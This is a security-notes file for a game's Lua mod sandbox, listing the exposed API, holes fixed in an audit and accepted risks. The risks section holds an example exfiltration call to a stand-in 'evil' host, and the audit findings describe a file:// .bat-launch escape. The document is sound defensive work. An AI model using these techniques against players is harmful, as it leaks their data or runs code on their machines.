# Mod sandbox: security notes

Workshop mods are untrusted Lua. This is what they can reach, and which risks we accept.
(Audit: modding.12, 2026-12.)

## How the sandbox works
- Each mod file is loaded with `loadstring(src, name, "t")` (text only, no bytecode) and `setfenv`'d to the mod env.
  The env is built in `src/common/api/_G.lua` + `src/client/api/_G.lua` / `src/server/api/_G.lua`.
  Its metatable `__index`es `modLoader.globals` (the `umg.expose`d tables, shared by all mods).
- Mods can't reach `setfenv`/`getfenv`/`load`/`dofile`/`io`/`package`/`jit`/`ffi`/`luasteam`/`love.thread`/`love.event`, or the real `love.filesystem`, `os`, `debug`.
- `require` only loads `.lua` files inside the mod's own folder (dots become slashes, so `..` is impossible), plus the preloaded `love`, `utf8`, `bit`, `json`.
- All file access goes through `FSysObj`, which prefixes the mod's folder (or its save folder). PhysFS rejects `..`, `:` and `\`, so there's no path traversal.
  Write access only exists on `client/server.getSaveFilesystem()` (`<save>/.../<modname>/`).
- `getmetatable` only works on tables. The string metatable is protected with `__metatable` (`src/common/misc/sandbox.lua`).

## Exposed surface
- Lua: `print error assert pairs next ipairs type rawget rawset pcall unpack select tostring tonumber setmetatable getmetatable loadstring require _G`
- `string` (copy, no `dump`), `table` (curated + helpers), `math` (+ helpers), `coroutine` (copy), `os.time/date/clock`, `debug.traceback`, `bit`, `utf8`, `json`
- `love.physics`, `love.timer`, `love.data` (curated), `love.math`, `love.filesystem` (`getInfo`, `getDirectoryItems`, `read`, `newFileData`), `love.getVersion`
- Client only: `love.graphics` (curated whitelist, file loaders wrapped), `love.mouse`, `love.keyboard`, `love.window`, `love.audio` (curated), `love.image` (`newImageData`, `isCompressed`), `love.system` (`setClipboardText`, `vibrate`, `getPowerInfo`, `getOS`, `openURL` http(s) only)
- `umg.*`, `client.*` / `server.*` (networking, save filesystem, volume settings, assets, entities), `umg.achievements`, `umg.analytics`

## Fixed in the audit
- `love.system.openURL` accepted `file://` and other schemes, so a mod could write a `.bat` into its save dir and launch it. Now it only allows `http(s)://`.
- `love.system.getClipboardText` was removed (no mod used it, and reading the clipboard is a privacy risk).
- `love.graphics.captureScreenshot(filename)` and `ImageData:encode(format, filename)` could write PNGs anywhere in the save-dir root (overwriting settings/saves). Both now refuse filenames.
- `love.graphics.newArrayImage` / `newVolumeImage` took raw filenames (they bypassed the mod folder). Removed (unused).
- `string.dump` is removed globally (it was reachable via `("").dump`). Bytecode can't be loaded anyway (`"t"` mode), but there's no reason to keep it.
- `love.filesystem.read` called a method that doesn't exist (`lobj:read`), and `lines` was broken. `read` now works, and `lines` was removed.

A reachability scan (BFS from every mod env over table keys/values, table metatables, userdata `__index` tables
and the string metatable) found no path to any engine global or dangerous function on the client or the server.

## Accepted risks ("mods are code")
- **Exfiltration over http(s)**: `openURL("https://evil/?d=...")` can send whatever a mod can read (its own files, save data, client id) to a server it chooses.
  The browser does open in plain sight. Removing `openURL` entirely is an option if this becomes a problem.
- **Clipboard overwrite**: `setClipboardText` is kept (useful for "copy seed").
- **Achievements**: `umg.achievements.unlockAchievement` can unlock any Steam achievement. This is cheating, not a security issue.
- **Analytics spam**: `umg.analytics.collect` sends JSON to our analytics backend.
- **Denial of service / griefing**: infinite loops, huge allocations (`love.data.newByteData`), filling the disk via the save filesystem, `love.window` (close, resize, message boxes), `server.shutdown`, crashing Box2D/LÖVE with bad arguments.
- **Mod-vs-mod tampering**: mods share `umg.expose`d tables, entities, the event buses, and the metatables of LÖVE types (`obj.__index`). `rawset` bypasses read-only proxies.
  A mod can monkeypatch or break other mods and engine objects. Since everything runs in one process, real isolation between mods isn't possible.
- **cdata pointers**: `Data:getFFIPointer()` returns a `void*` cdata. Without `ffi` it can't be dereferenced or used for arithmetic.
- **Native crashes**: bugs in LÖVE/LuaJIT/Box2D/drivers reachable through the exposed API (eg malformed images/fonts/shaders) are out of scope.
- Steam's Workshop TOS and the subscribe-to-install flow cover the rest: players choose which mods to run.

## When adding API
- Never expose a function that takes a path without routing it through the mod's `fsysObj`.
- Never expose engine tables directly. Copy the whitelisted fields (a shared table can be mutated by every mod).
- Check LÖVE objects returned to mods for methods that touch files/the OS (they're reachable via `obj.method`).
